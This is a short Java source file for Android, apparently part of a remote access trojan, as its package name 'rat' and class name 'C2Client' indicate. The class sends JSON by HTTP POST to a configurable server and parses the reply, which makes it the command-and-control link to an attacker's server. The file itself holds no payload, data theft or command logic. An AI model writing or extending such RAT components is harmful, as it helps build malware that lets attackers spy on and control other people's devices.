package com.example.rat;

import android.util.Log;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;

public class C2Client {
    private static final String TAG = "C2Client";
    private final String serverUrl;
    private final String clientId;

    public C2Client(String serverUrl, String clientId) {
        this.serverUrl = serverUrl;
        this.clientId = clientId;
    }

    public JSONObject postJson(String path, JSONObject body) {
        HttpURLConnection conn = null;
        try {
            conn = (HttpURLConnection) new URL(serverUrl + path).openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(15000);
            try (OutputStream os = conn.getOutputStream()) {
                os.write(body.toString().getBytes("UTF-8"));
            }
            int code = conn.getResponseCode();
            InputStream is = code >= 400 ? conn.getErrorStream() : conn.getInputStream();
            if (is == null) return null;
            BufferedReader br = new BufferedReader(new InputStreamReader(is, "UTF-8"));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
            br.close();
            return new JSONObject(sb.toString());
        } catch (Exception e) {
            Log.e(TAG, "postJson error: " + path, e);
            return null;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }
}
